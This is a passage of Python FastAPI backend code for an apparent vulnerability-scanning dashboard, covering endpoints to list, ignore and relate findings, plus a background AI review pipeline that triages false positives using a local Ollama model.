    q = db.query(Finding)
    # Exclude FIXED and IGNORED by default; caller must explicitly pass status= to see them
    if status:
        q = q.filter(Finding.status == status)
    else:
        q = q.filter(Finding.status == VulnStatus.OPEN)
    if severity:
        q = q.filter(Finding.severity == severity)
    total = q.count()
    findings = q.order_by(Finding.id.desc()).offset(offset).limit(limit).all()
    return {
        "total": total,
        "findings": [_finding_to_dict(f) for f in findings],
    }


@app.get("/api/vulnerabilities/{vuln_id}")
def get_vulnerability(
    vuln_id: int,
    db: Session = Depends(get_db),
    current_user: User = Depends(get_current_user),
):
    f = db.query(Finding).filter(Finding.id == vuln_id).first()
    if not f:
        raise HTTPException(status_code=404, detail="Vulnerability not found")
    events = (
        db.query(VulnerabilityEvent)
        .filter(VulnerabilityEvent.finding_id == vuln_id)
        .order_by(VulnerabilityEvent.timestamp)
        .all()
    )
    d = _enrich_single(_finding_to_dict(f))
    d["events"] = [
        {
            "id": e.id,
            "event_type": e.event_type.value if e.event_type else None,
            "user_id": e.user_id,
            "username": e.user.username if e.user else None,
            "timestamp": e.timestamp.isoformat() if e.timestamp else None,
            "notes": e.notes,
        }
        for e in events
    ]
    return d


@app.get("/api/vulnerabilities/{vuln_id}/gnn-graph")
def get_vulnerability_gnn_graph(
    vuln_id: int,
    db: Session = Depends(get_db),
    current_user: User = Depends(get_current_user),
):
    """Return the GNN taint traversal path for a GNN-detected finding.

    Tries stored traversal_path first; falls back to live CPG rebuild.
    """
    f = db.query(Finding).filter(Finding.id == vuln_id).first()
    if not f:
        raise HTTPException(status_code=404, detail="Vulnerability not found")

    # Live path: rebuild CPG from the source file on demand
    if f.file_path and f.vuln_type:
        try:
            from core.gnn.gnn_scanner import scan_file_gnn
            gnn_findings, _meta = scan_file_gnn(f.file_path)
            for gf in gnn_findings:
                if (gf.get("line_number") == f.line_number
                        and gf.get("vuln_type") == f.vuln_type):
                    tp = gf.get("traversal_path", [])
                    return {
                        "traversal_path":     tp,
                        "scan_type":          "GNN",
                        "taint_score":        gf.get("taint_score", 0.0),
                        "path_length":        len(tp),
                        "sanitizer_distance": gf.get("sanitizer_distance", 99),
                        "ml_confidence":      gf.get("ml_confidence", 0.0),
                        "gnn_model":          "deterministic-v1",
                    }
        except Exception as exc:
            log.warning("[GNN] Live graph build failed for %d: %s", vuln_id, exc)

    raise HTTPException(
        status_code=404,
        detail="GNN taint path not available — enable GNN or re-scan with OWASPGUARD_GNN_ENABLED=true"
    )


# ── Ignore System ──────────────────────────────────────────────────────────

class IgnoreRequest(BaseModel):
    category: str  # IGNORE_HERE | IGNORE_COMPLETELY | FALSE_POSITIVE
    reason: str    # Required, min 5 chars


@app.post("/api/vulnerabilities/{vuln_id}/ignore")
def ignore_vulnerability(
    vuln_id: int,
    body: IgnoreRequest,
    db: Session = Depends(get_db),
    current_user: User = Depends(require_admin),
):
    """Ignore a vulnerability with category and reason (admin only)."""
    f = db.query(Finding).filter(Finding.id == vuln_id).first()
    if not f:
        raise HTTPException(status_code=404, detail="Vulnerability not found")

    if len(body.reason.strip()) < 5:
        raise HTTPException(status_code=400, detail="Reason must be at least 5 characters")

    # Validate category
    try:
        cat = IgnoreCategory(body.category)
    except ValueError:
        raise HTTPException(status_code=400, detail=f"Invalid category. Use: IGNORE_HERE, IGNORE_COMPLETELY, FALSE_POSITIVE")

    now = datetime.now(timezone.utc)
    f.status = VulnStatus.IGNORED
    f.ignore_category = cat
    f.ignore_reason = body.reason.strip()
    f.ignored_by = current_user.id
    f.ignored_at = now

    event = VulnerabilityEvent(
        finding_id=f.id,
        event_type=EventType.IGNORED,
        user_id=current_user.id,
        notes=f"[{cat.value}] {body.reason.strip()} (by {current_user.username})",
    )
    db.add(event)
    db.commit()

    # FP Feedback Loop: record dismissal and learn from it
    if cat == IgnoreCategory.FALSE_POSITIVE and _FP_ENGINE_AVAILABLE:
        try:
            record_fp_feedback(f, current_user.id, body.reason.strip(), db)
        except Exception as _fp_exc:
            log.warning("[FPFeedback] Non-fatal error recording feedback: %s", _fp_exc)

    # GNN Label: record human-confirmed FP for retraining
    try:
        from api.db import GNNLabel as _GNNLabel
        _lbl = 0 if cat == IgnoreCategory.FALSE_POSITIVE else 1
        _gl = _GNNLabel(
            finding_id=f.id,
            label=_lbl,
            source="human",
            confidence=1.0,
            notes=f"{cat.value}: {body.reason.strip()[:200]}",
        )
        db.add(_gl)
        db.commit()
        # Every 200 human labels -> schedule GNN retrain
        _total_labels = db.query(_GNNLabel).count()
        if _total_labels % 200 == 0:
            try:
                from core.gnn_trainer import schedule_retrain
                schedule_retrain(reason=f"auto: {_total_labels} human labels")
            except Exception:
                pass
    except Exception as _gnn_le:
        log.debug("[GNNLabel] Non-fatal: %s", _gnn_le)

    return {
        "message": f"Vulnerability {vuln_id} ignored",
        "status": "IGNORED",
        "category": cat.value,
        "ignored_by": current_user.username,
        "ignored_at": now.isoformat(),
    }


class BulkIgnoreRequest(BaseModel):
    finding_ids: List[int]
    category: str
    reason: str


@app.post("/api/vulnerabilities/bulk-ignore")
def bulk_ignore_vulnerabilities(
    body: BulkIgnoreRequest,
    db: Session = Depends(get_db),
    current_user: User = Depends(require_admin),
):
    """Bulk ignore multiple vulnerabilities with the same category/reason (admin only)."""
    if len(body.reason.strip()) < 5:
        raise HTTPException(status_code=400, detail="Reason must be at least 5 characters")
    try:
        cat = IgnoreCategory(body.category)
    except ValueError:
        raise HTTPException(status_code=400, detail="Invalid category")

    now = datetime.now(timezone.utc)
    ignored_count = 0

    for fid in body.finding_ids:
        f = db.query(Finding).filter(Finding.id == fid).first()
        if not f or f.status == VulnStatus.IGNORED:
            continue

        f.status = VulnStatus.IGNORED
        f.ignore_category = cat
        f.ignore_reason = body.reason.strip()
        f.ignored_by = current_user.id
        f.ignored_at = now

        event = VulnerabilityEvent(
            finding_id=f.id,
            event_type=EventType.IGNORED,
            user_id=current_user.id,
            notes=f"[{cat.value}] [BULK] {body.reason.strip()} (by {current_user.username})",
        )
        db.add(event)
        ignored_count += 1

    db.commit()
    return {"message": f"{ignored_count} vulnerabilities ignored", "ignored_count": ignored_count}


# ═══════════════════════════════════════════════════════════════════════════
# AI REVIEW CENTER — Deep Ollama-powered re-verification pipeline
# ═══════════════════════════════════════════════════════════════════════════

# Import scorer from core
# Import new 4-layer verification pipeline
try:
    from OWASPGuard.core.ollama_verifier import (
        compute_confidence_score, AI_REVIEW_THRESHOLD,
        prescreen, run_class_engine, trace_taint, combine_ensemble,
        classify_findings_heuristic,
        _build_cot_prompt, _call_ollama, parse_llm_response,
        _ensure_ollama_running, Verdict, ClassEngineResult, TaintResult,
    )
    _SCORER_AVAILABLE = True
except ImportError:
    try:
        from core.ollama_verifier import (
            compute_confidence_score, AI_REVIEW_THRESHOLD,
            prescreen, run_class_engine, trace_taint, combine_ensemble,
            classify_findings_heuristic,
            _build_cot_prompt, _call_ollama, parse_llm_response,
            _ensure_ollama_running, Verdict, ClassEngineResult, TaintResult,
        )
        _SCORER_AVAILABLE = True
    except ImportError:
        _SCORER_AVAILABLE = False
        log.warning("[AIReview] Could not import ollama_verifier — heuristic fallback only")


# ── Global AI Review State ────────────────────────────────────────────────────
_ai_review_state: dict = {
    "status": "idle",          # idle | running | done | error
    "mode": None,              # "full" | "auto_triage"
    "progress": 0,
    "total": 0,
    "suppressed": 0,
    "kept": 0,
    "uncertain": 0,
    "started_at": None,
    "finished_at": None,
    "results": [],             # last 50 per-finding results (for live feed)
    "error": None,
}
_ai_review_lock = threading.Lock()


def _finding_to_review_dict(f: "Finding") -> dict:
    """Convert a DB Finding to a dict suitable for compute_confidence_score / _build_prompt."""
    return {
        "id": f.id,
        "file_path": f.file_path or "",
        "line_number": f.line_number,
        "line_content": f.code_snippet or "",
        "code_snippet": f.code_snippet or "",
        "context_window": f.context_window or f.code_snippet or "",
        "vuln_type": f.vuln_type or "",
        "type": f.vuln_type or "",
        "description": f.description or "",
        "owasp_category": f.owasp_category or "",
        "severity": f.severity or "MEDIUM",
        "ml_confidence": f.ml_confidence,
        "ai_verdict": f.ai_verdict,
        "ai_confidence": f.ai_confidence,
        "gnn_score": f.gnn_score,
        "scan_type": f.scan_type or "",
        "rule_id": f.rule_id or "",
        "package": f.package or "",
        "version": f.version or "",
        "cve_id": f.cve_id or "",
    }



def _commit_with_retry(db, max_retries=5, base_delay=0.5):
    """Commit a SQLAlchemy session with exponential-backoff retry for SQLite lock errors."""
    import time as _t
    for attempt in range(max_retries):
        try:
            db.commit()
            return
        except Exception as exc:
            if "locked" in str(exc).lower() and attempt < max_retries - 1:
                wait = base_delay * (2 ** attempt)
                log.warning("[AIReview] DB locked, retry %d/%d in %.1fs", attempt+1, max_retries, wait)
                db.rollback()
                _t.sleep(wait)
            else:
                raise

def _run_ai_review_task(admin_id: int, mode: str = "full", threshold: float = None, workers: int = 4):
    """
    Background thread: re-evaluate OPEN findings through a 2-stage pipeline.

    Stage 1 — Heuristic fast-pass (synchronous, instant):
        Every finding runs through _is_obvious_false_positive().
        Clear FPs are committed immediately without touching Ollama.
        Findings already confirmed by Ollama (ai_verdict=FP, conf≥0.75)
        are also fast-tracked without re-querying.

    Stage 2 — Parallel Ollama verification (ThreadPoolExecutor, 4 workers):
        Only ambiguous findings that passed Stage 1 are sent to phi3:mini.
        Multiple findings are verified in parallel, dramatically improving
        throughput from ~35s/finding sequential → ~35s per batch of 4.

    mode = "full"         → all OPEN findings
    mode = "auto_triage"  → only findings with composite score < threshold
    """
    import concurrent.futures

    # ── IMMEDIATELY set "running" ─────────────────────────────────────────────
    with _ai_review_lock:
        _ai_review_state.update({
            "status": "running", "mode": mode,
            "progress": 0, "suppressed": 0, "kept": 0, "uncertain": 0,
            "started_at": datetime.now(timezone.utc).isoformat(),
            "finished_at": None, "results": [], "error": None,
        })

    if threshold is None:
        threshold = AI_REVIEW_THRESHOLD if _SCORER_AVAILABLE else 0.55

    # Require very high confidence for auto-suppression — heuristics alone must NOT suppress.
    # Ollama must genuinely confirm the FP verdict at this threshold.
    _FP_SUPPRESS_CONF = 0.88

    db = None
    try:
        try:
            from OWASPGuard.api.db import SessionLocal as _SL
        except ImportError:
            from api.db import SessionLocal as _SL
        db = _SL()

        # ── Load open findings ────────────────────────────────────────────────
        open_findings = db.query(Finding).filter(Finding.status == VulnStatus.OPEN).all()

        # ── Build queue (filter by confidence for auto_triage) ────────────────
        # IMPORTANT: skip findings already AI-confirmed as FP — they don't need re-verification
        queue = []
        already_done = 0
        for f in open_findings:
            # Already confirmed as FP at high confidence? Skip re-verification.
            if (f.ai_verdict == "FALSE_POSITIVE"
                    and f.ai_confidence is not None
                    and float(f.ai_confidence) >= _FP_SUPPRESS_CONF):
                already_done += 1
                continue

            if mode == "auto_triage" and _SCORER_AVAILABLE:
                d = _finding_to_review_dict(f)
                score = compute_confidence_score(d)
                if score >= threshold:
                    already_done += 1
                    continue  # above threshold — no re-verification needed
                queue.append((f, score))
            else:
                d = _finding_to_review_dict(f) if _SCORER_AVAILABLE else {}
                score = compute_confidence_score(d) if _SCORER_AVAILABLE else 0.50
                queue.append((f, score))

        total = len(queue)
        with _ai_review_lock:
            _ai_review_state["total"] = total

        log.info("[AIReview] %s — %d queued, %d skipped (already verified) threshold=%.2f",
                 mode, total, already_done, threshold)

        if total == 0:
            with _ai_review_lock:
                _ai_review_state.update({
                    "status": "done", "progress": 0, "total": 0,
                    "suppressed": 0, "kept": 0, "uncertain": 0,
                    "finished_at": datetime.now(timezone.utc).isoformat(),
                })
            return

        # ── Check Ollama (quick, 2s max) ──────────────────────────────────────
        ollama_ok = False
        if _SCORER_AVAILABLE:
            try:
                import ollama as _ol
                _ol.list()
                ollama_ok = True
            except Exception:
                try:
                    import subprocess as _sp, time as _t
                    _sp.Popen(["ollama", "serve"], stdout=_sp.DEVNULL, stderr=_sp.DEVNULL)
                    _t.sleep(2)
                    import ollama as _ol2
                    _ol2.list()
                    ollama_ok = True
                except Exception:
                    pass

        log.info("[AIReview] ollama_ok=%s workers=%d", ollama_ok, workers)

        now = datetime.now(timezone.utc)
        suppressed = kept = uncertain = 0
        recent_results = []

        # Thread-safe counter for parallel progress tracking
        import threading as _th
        _counter_lock = _th.Lock()
        done_count = [0]  # mutable list for closure

        def _apply_verdict_to_db(f, verdict, confidence, reasoning, pre_score, mode_str):
            """Apply a verdict to the DB record. Called from main thread after parallel results."""
            entry = {
                "id": f.id,
                "file_path": f.file_path or "",
                "vuln_type": f.vuln_type or "",
                "severity": f.severity or "MEDIUM",
                "pre_score": pre_score,
                "verdict": verdict,
                "confidence": confidence,
                "reasoning": reasoning,
                "action": None,
            }
            if verdict == "FALSE_POSITIVE" and confidence >= _FP_SUPPRESS_CONF:
                reason_text = f"[AI Review/{mode_str}] {reasoning or 'AI confirmed FP'} (conf={confidence:.0%})"
                f.status          = VulnStatus.IGNORED
                f.ignore_category = IgnoreCategory.FALSE_POSITIVE
                f.ignore_reason   = reason_text[:1000]
                f.ignored_by      = admin_id
                f.ignored_at      = now
                f.ai_verdict      = verdict
                f.ai_confidence   = confidence
                f.ai_reasoning    = reasoning
                f.verification_status = "AI_VERIFIED"
                db.add(VulnerabilityEvent(
                    finding_id=f.id,
                    event_type=EventType.AUTO_IGNORED,
                    user_id=admin_id,
                    notes=reason_text[:500],
                ))
                # ── Auto-learn: feed this AI FP verdict into the FP pattern engine ──
                try:
                    record_fp_feedback(f, admin_id, f"[AI-triage] {reasoning[:200]}", db)
                except Exception as _fpe:
                    log.debug("[AIReview] FP auto-learn failed for %s: %s", f.id, _fpe)
                entry["action"] = "suppressed"
                return entry, "suppressed"
            elif verdict == "UNCERTAIN":
                f.verification_status = "NEEDS_REVIEW"
                f.ai_verdict          = verdict
                f.ai_confidence       = confidence
                f.ai_reasoning        = reasoning
                entry["action"] = "needs_review"
                return entry, "uncertain"
            else:
                f.ai_verdict          = verdict
                f.ai_confidence       = confidence
                f.ai_reasoning        = reasoning
                f.verification_status = "AI_VERIFIED"
                entry["action"] = "kept_open"
                return entry, "kept"

        def _ollama_verify_one(finding_id_fdict_score):
            """Worker: runs the full 4-layer pipeline for one finding."""
            fid, fdict, pre_score = finding_id_fdict_score
            try:
                # Layer 0 — Pre-screen
                pre = prescreen(fdict)
                if pre:
                    return (
                        fid,
                        pre.verdict.value,
                        pre.confidence,
                        pre.reasoning,
                        "PRESCREEN",
                    )

                # Layer 1 — Class Engine
                code = (fdict.get('context_window') or fdict.get('line_content') or
                        fdict.get('code_snippet') or '')
                class_r = run_class_engine(fdict, code)

                # Layer 2 — Taint Tracer
                taint_r = trace_taint(code, fdict)

                # Layer 3 — LLM (only if needed)
                llm_r = None
                needs_llm = (
                    class_r.verdict.value == "UNCERTAIN" or
                    class_r.confidence < 0.65 or
                    (class_r.verdict.value == "FALSE_POSITIVE" and
                     taint_r.has_user_source and taint_r.reaches_sink) or
                    (class_r.verdict.value == "TRUE_POSITIVE" and not taint_r.has_user_source) or
                    (fdict.get('severity') or '').upper() in ('CRITICAL', 'HIGH')
                )
                if needs_llm:
                    prompt = _build_cot_prompt(fdict, class_r, taint_r)
                    raw = _call_ollama("phi3:mini", prompt)
                    if raw:
                        llm_r = parse_llm_response(raw)

                # Ensemble
                ensemble = combine_ensemble(fdict, class_r, taint_r, llm_r)

                # Auto-learn FP → feed into FP pattern engine
                if (ensemble.verdict.value == "FALSE_POSITIVE" and
                        ensemble.confidence >= 0.80 and _FP_ENGINE_AVAILABLE):
                    try:
                        from core.fp_feedback_engine import record_fp_feedback as _rfp
                        from api.db import SessionLocal as _SL
                        _db2 = _SL()
                        try:
                            _rfp(fdict, user_id=0,
                                 reason=f"[AIReview-auto] {ensemble.reasoning[:200]}",
                                 db=_db2)
                            _db2.commit()
                        except Exception:
                            _db2.rollback()
                        finally:
                            _db2.close()
                    except Exception as _le:
                        log.debug("[AIReview] FP auto-learn failed: %s", _le)

                # GNN Label: record AI ensemble verdict for retraining
                try:
                    from api.db import GNNLabel as _GNNLabel, SessionLocal as _SL3
                    _db3 = _SL3()
                    try:
                        _gl = _GNNLabel(
                            finding_id=fid,
                            label=1 if ensemble.verdict.value == "TRUE_POSITIVE" else 0,
                            source="ai_ensemble",
                            confidence=ensemble.confidence,
                            notes=ensemble.reasoning[:200],
                        )
                        _db3.add(_gl)
                        _db3.commit()
                    except Exception:
                        _db3.rollback()
                    finally:
                        _db3.close()
                except Exception as _gnn_le:
                    log.debug("[GNNLabel] ai_ensemble non-fatal: %s", _gnn_le)

                return (
                    fid,
                    ensemble.verdict.value,
                    ensemble.confidence,
                    ensemble.reasoning[:500],
                    ensemble.verification_status,
                )
            except Exception as exc:
                log.warning("[AIReview] 4-layer pipeline error for finding %s: %s", fid, exc)
                return (fid, "UNCERTAIN", 0.45, f"Pipeline error: {exc}", "ERROR")

        # ── STAGE 1: Absolute-certainty fast-pass (lock files, hashes ONLY) ──
        # IMPORTANT: Only suppress findings we are 99%+ certain are FPs.
        # This is intentionally narrow: test files, env-var lookups, ambiguous
        # findings all go to Ollama for genuine AI review.
        # Heuristic alone must NEVER suppress a real vulnerability.
        heuristic_queue  = []   # all findings going to Ollama
        immediate_results = []   # absolute certainty FPs (lock files, hash lines)
        fid_to_finding = {f.id: (f, score) for f, score in queue}

        def _is_absolute_certain_fp(fdict: dict) -> bool:
            """Ultra-conservative pre-filter — only 99%+ certain FPs.
            Lock files and base64 integrity hashes are the only safe auto-skips.
            Everything else must go through Ollama."""
            import os as _os, re as _re
            file_path = (fdict.get('file_path') or '').lower()
            fname = _os.path.basename(file_path)
            line  = (fdict.get('line_content') or fdict.get('code_snippet') or '').strip()
            # Absolute certainty: package lock / manifest files
            _LOCK_FILES = {
                'package-lock.json', 'yarn.lock', 'npm-shrinkwrap.json',
                'pipfile.lock', 'poetry.lock', 'gemfile.lock', 'composer.lock',
                'cargo.lock', 'go.sum', 'pnpm-lock.yaml',
            }
            if fname.lower() in _LOCK_FILES:
                return True
            # Absolute certainty: SHA-integrity hash lines in JSON
            if _re.search(r'(?:sha\d+|md5)-[A-Za-z0-9+/=]{30,}', line, _re.IGNORECASE):
                return True
            # Absolute certainty: minified/compiled files
            for ext in ('.min.js', '.min.css', '.pyc'):
                if fname.endswith(ext):
                    return True
            return False

        for f, pre_score in queue:
            fdict = _finding_to_review_dict(f)
            if _is_absolute_certain_fp(fdict):
                entry, action = _apply_verdict_to_db(
                    f, "FALSE_POSITIVE", 0.96,
                    "Absolute certainty FP: lock file / compiled file / integrity hash — not executable code.",
                    pre_score, mode,
                )
                immediate_results.append(entry)
                if action == "suppressed": suppressed += 1
                elif action == "uncertain": uncertain += 1
                else: kept += 1
            else:
                # Everything else — including test files, env-var lookups, comments —
                # goes to Ollama for genuine AI review.
                heuristic_queue.append((f.id, fdict, pre_score))

        # Commit Stage 1 results immediately
        if immediate_results:
            _commit_with_retry(db)
            recent_results.extend(immediate_results[-50:])
            done_count[0] = len(immediate_results)
            with _ai_review_lock:
                _ai_review_state["progress"]   = done_count[0]
                _ai_review_state["suppressed"] = suppressed
                _ai_review_state["kept"]       = kept
                _ai_review_state["uncertain"]  = uncertain
                _ai_review_state["results"]    = recent_results[-50:]

        log.info("[AIReview] Stage 1 done — %d absolute-certainty FPs, %d queued for Ollama",
                 len(immediate_results), len(heuristic_queue))

        # ── STAGE 2: Parallel Ollama verification ─────────────────────────────
        if heuristic_queue:
            if not ollama_ok:
                # ── IMPORTANT: Ollama unavailable — DO NOT suppress via heuristics ──
                # When AI review is not available, we CANNOT make suppression decisions.
                # Mark all findings as NEEDS_REVIEW so a human can triage them.
                log.warning("[AIReview] Ollama unavailable — flagging %d findings for human review (no auto-suppression)",
                            len(heuristic_queue))
                for fid, fdict, pre_score in heuristic_queue:
                    f = fid_to_finding[fid][0]
                    # Flag for human review — never suppress without AI confirmation
                    f.verification_status = "NEEDS_REVIEW"
                    f.ai_verdict          = "UNCERTAIN"
                    f.ai_confidence       = 0.0
                    f.ai_reasoning        = "[Ollama unavailable] Flagged for manual review — no automated verdict possible."
                    entry = {
                        "id": f.id,
                        "file_path": f.file_path or "",
                        "vuln_type": f.vuln_type or "",
                        "severity": f.severity or "MEDIUM",
                        "pre_score": pre_score,
                        "verdict": "UNCERTAIN",
                        "confidence": 0.0,
                        "reasoning": "Ollama unavailable — flagged for manual review.",
                        "action": "needs_review",
                    }
                    recent_results.append(entry)
                    uncertain += 1
                    done_count[0] += 1

                    with _ai_review_lock:
                        _ai_review_state["progress"]   = done_count[0]
                        _ai_review_state["suppressed"] = suppressed
                        _ai_review_state["kept"]       = kept
                        _ai_review_state["uncertain"]  = uncertain
                        _ai_review_state["results"]    = recent_results[-50:]

                    if done_count[0] % 10 == 0:
                        _commit_with_retry(db)
            else:
                # Parallel Ollama verification with `workers` threads
                batch_size = workers * 3  # submit batches to avoid memory overload
                ol_pending = list(heuristic_queue)

                with concurrent.futures.ThreadPoolExecutor(max_workers=workers) as pool:
                    while ol_pending:
                        batch = ol_pending[:batch_size]
                        ol_pending = ol_pending[batch_size:]

                        futures = {pool.submit(_ollama_verify_one, item): item for item in batch}
                        for future in concurrent.futures.as_completed(futures):
                            item = futures[future]
                            fid  = item[0]
                            pre_score = item[2]
                            f = fid_to_finding[fid][0]
                            try:
                                fid_r, verdict, confidence, reasoning, vstatus = future.result()
                            except Exception as fe:
                                log.warning("[AIReview] Future failed for %s: %s", fid, fe)
                                verdict, confidence, reasoning, vstatus = "UNCERTAIN", 0.30, "Worker error.", "ERROR"

                            entry, action = _apply_verdict_to_db(
                                f, verdict, confidence, reasoning, pre_score, mode)
                            # Store verification_status from pipeline layer
                            if vstatus and vstatus not in ("ERROR",):
                                f.verification_status = vstatus
                            recent_results.append(entry)
                            if action == "suppressed": suppressed += 1
                            elif action == "uncertain": uncertain += 1
                            else: kept += 1
                            done_count[0] += 1

                            with _ai_review_lock:
                                _ai_review_state["progress"]   = done_count[0]
                                _ai_review_state["suppressed"] = suppressed
                                _ai_review_state["kept"]       = kept
                                _ai_review_state["uncertain"]  = uncertain
                                _ai_review_state["results"]    = recent_results[-50:]

                        _commit_with_retry(db)  # commit after each batch with lock retry

        _commit_with_retry(db)

        with _ai_review_lock:
            _ai_review_state.update({
                "status": "done",
                "progress": total, "total": total,
                "suppressed": suppressed, "kept": kept, "uncertain": uncertain,
                "finished_at": datetime.now(timezone.utc).isoformat(),
                "results": recent_results[-50:],
            })
        log.info("[AIReview] Done — suppressed=%d kept=%d uncertain=%d", suppressed, kept, uncertain)

    except Exception as exc:
        log.exception("[AIReview] failed: %s", exc)
        with _ai_review_lock:
            _ai_review_state.update({
                "status": "error",
                "error": str(exc),
                "finished_at": datetime.now(timezone.utc).isoformat(),
            })
    finally:
        if db is not None:
            db.close()



class AIReviewRequest(BaseModel):
    mode: str = "full"                    # "full" | "auto_triage"
    threshold: Optional[float] = None     # override default 0.55
    workers: int = 4                      # parallel Ollama workers (1-8)


@app.post("/api/ai-review/start")
def start_ai_review(
    body: AIReviewRequest,
    background_tasks: BackgroundTasks,
    db: Session = Depends(get_db),
    current_user: User = Depends(require_admin),
):
    """
    Start a deep AI-powered re-verification of all (or low-confidence) findings.

    mode='full'        → every OPEN finding goes through Ollama
    mode='auto_triage' → only findings with composite confidence < threshold

    Returns immediately; poll /api/ai-review/status for live progress.
    """
    with _ai_review_lock:
        if _ai_review_state.get("status") == "running":
            raise HTTPException(status_code=409, detail="An AI review is already in progress")
        _ai_review_state.update({
            "status": "starting", "mode": body.mode,
            "progress": 0, "total": 0,
            "suppressed": 0, "kept": 0, "uncertain": 0,
            "started_at": datetime.now(timezone.utc).isoformat(),
            "finished_at": None, "results": [], "error": None,
        })

    threshold = body.threshold if body.threshold is not None else (
        AI_REVIEW_THRESHOLD if _SCORER_AVAILABLE else 0.55
    )

    t = threading.Thread(
        target=_run_ai_review_task,
        args=(current_user.id, body.mode, threshold, max(1, min(8, body.workers))),
        daemon=True,
    )
    t.start()
    return {"message": f"AI review ({body.mode}) started with {body.workers} workers", "status": "running"}


@app.get("/api/ai-review/status")
def get_ai_review_status(current_user: User = Depends(get_current_user)):
    """Poll for AI review progress + per-finding result feed."""
    with _ai_review_lock:
        return dict(_ai_review_state)


@app.get("/api/ai-review/stats")
def get_ai_review_stats(
    db: Session = Depends(get_db),
    current_user: User = Depends(get_current_user),
):
    """
    Confidence distribution stats for the AI Review Settings panel.

    Returns counts bucketed as: high (≥0.75), medium (0.55–0.75),
    low (<0.55, needs review), and unverified (no AI run yet).
    """
    threshold = AI_REVIEW_THRESHOLD if _SCORER_AVAILABLE else 0.55

    open_findings = db.query(Finding).filter(Finding.status == VulnStatus.OPEN).all()

    high = medium = low = unverified = 0
    for f in open_findings:
        if f.ai_verdict is None and f.ml_confidence is None:
            unverified += 1
            continue
        d = _finding_to_review_dict(f)
        score = compute_confidence_score(d) if _SCORER_AVAILABLE else 0.50
        if score >= 0.75:
            high += 1
        elif score >= threshold:
            medium += 1
        else:
            low += 1

    return {
        "total_open": len(open_findings),
        "high_confidence": high,
        "medium_confidence": medium,
        "low_confidence": low,
        "unverified": unverified,
        "needs_ai_review": low + unverified,
        "threshold": threshold,
        "scorer_available": _SCORER_AVAILABLE,
    }


@app.post("/api/ai-review/auto-triage")
def trigger_auto_triage(
    background_tasks: BackgroundTasks,
    db: Session = Depends(get_db),
    current_user: User = Depends(require_admin),
):
    """
    Lightweight auto-triage: only processes findings with score < threshold.
    Called manually from Settings or automatically after a new scan.
    """
    with _ai_review_lock:
        if _ai_review_state.get("status") == "running":
            return {"message": "Review already running", "status": "running"}

    t = threading.Thread(
        target=_run_ai_review_task,
        args=(current_user.id, "auto_triage", AI_REVIEW_THRESHOLD if _SCORER_AVAILABLE else 0.55),
        daemon=True,
    )
    t.start()
    return {"message": "Auto-triage started", "status": "running"}


# NOTE: This route MUST be defined BEFORE the /{vuln_id} routes to avoid path conflicts
@app.get("/api/vulnerabilities/ignored")
def list_ignored_vulnerabilities(
    limit: int = Query(200, ge=1, le=1000),
    db: Session = Depends(get_db),
    current_user: User = Depends(get_current_user),
):
    """List all ignored vulnerabilities with their ignore metadata."""
    findings = (
        db.query(Finding)
        .filter(Finding.status == VulnStatus.IGNORED)
        .order_by(Finding.ignored_at.desc().nullslast())
        .limit(limit)
        .all()
    )
    result = []
    for f in findings:
        d = _finding_to_dict(f)
        # Get the user who ignored it
        if f.ignored_by:
            u = db.query(User).filter(User.id == f.ignored_by).first()
            d["ignored_by_username"] = u.username if u else None
        result.append(d)
    return {"total": len(result), "findings": result}


@app.get("/api/vulnerabilities/{vuln_id}/related")
def get_related_vulnerabilities(
    vuln_id: int,
    db: Session = Depends(get_db),
    current_user: User = Depends(get_current_user),
):
    """Find related/grouped violations for a finding.

    Uses the same deduplication key as the dashboard so that:
    - SCA findings: all entries with the same advisory (CVE/GHSA + file) are shown,
      including identical package scan results that were collapsed in the main view.
    - SAST findings: same-normalized-vuln-type findings across the repo are shown,
      with same-file occurrences listed first.
    FIXED and IGNORED findings are excluded.
    """
    f = db.query(Finding).filter(Finding.id == vuln_id).first()
    if not f:
        raise HTTPException(status_code=404, detail="Vulnerability not found")

    norm = _normalize_vuln_type_global((f.vuln_type or "").lower().strip())
    source_file = (f.file_path or "").lower()
    fp = source_file

    # Determine if this is an SCA finding using same logic as _deduplicate_findings
    is_sca = (
        (f.scan_type or "").upper() == "SCA"
        or (f.rule_id or "").upper().startswith("SCA-")
        or bool(f.cve_id)
        or bool(f.package)
        or "package.json" in fp
        or "requirements.txt" in fp
        or "pipfile" in fp
        or "go.sum" in fp
        or "pom.xml" in fp
        or "yarn.lock" in fp
    )

    # All OPEN findings (exclude self, exclude FIXED/IGNORED)
    all_findings = (
        _fp_base_query(db)
        .filter(Finding.id != vuln_id)
        .order_by(Finding.last_seen.desc())
        .limit(1000)
        .all()
    )

    same_file = []   # exact duplicates (same advisory + same file for SCA; same line for SAST)
    cross_file = []  # same type, different file

    # For SCA: compute the advisory key of the source finding
    if is_sca:
        src_cve = (f.cve_id or "").strip().upper()
        src_pkg = (f.package or "").strip().lower()
        src_ver = (f.version or "").strip()
        src_rule = (f.rule_id or "").strip().upper()
        src_advisory = src_cve or src_rule or f"{src_pkg}@{src_ver}" or norm

    for rf in all_findings:
        rf_norm = _normalize_vuln_type_global((rf.vuln_type or "").lower().strip())
        rf_fp = (rf.file_path or "").lower()
        d = _finding_to_dict(rf)

        if is_sca:
            # For SCA: include findings that share the same advisory in the same file
            # (these are the exact duplicates that were collapsed in the dashboard)
            # Also include same-type findings from other files as cross-file related
            rf_cve = (rf.cve_id or "").strip().upper()
            rf_pkg = (rf.package or "").strip().lower()
            rf_ver = (rf.version or "").strip()
            rf_rule = (rf.rule_id or "").strip().upper()
            rf_advisory = rf_cve or rf_rule or f"{rf_pkg}@{rf_ver}" or rf_norm

            if rf_advisory == src_advisory and rf_fp == source_file:
                d["relation"] = "same_file"
                d["relation_label"] = "duplicate"
                same_file.append(d)
            elif rf_norm == norm and rf_fp != source_file:
                d["relation"] = "cross_file"
                d["relation_label"] = "same advisory, different file"
                cross_file.append(d)
        else:
            # For SAST: group by same normalized type
            if rf_norm != norm:
                continue
            if rf_fp == source_file:
                d["relation"] = "same_file"
                d["relation_label"] = "same file"
                same_file.append(d)
            else:
                d["relation"] = "cross_file"
                d["relation_label"] = "different file"
                cross_file.append(d)

    related = same_file + cross_file   # same-file duplicates first

    return {
        "source_id": vuln_id,
        "source_vuln_type": f.vuln_type,
        "normalized_type": norm,
        "is_sca": is_sca,
        "same_file_count": len(same_file),
        "cross_file_count": len(cross_file),
        "total": len(related),
        "findings": related,
    }


def _normalize_vuln_type_global(vt):
    """Global version of vuln_type normalizer for related violations matching."""
    vt = vt.lower().strip()
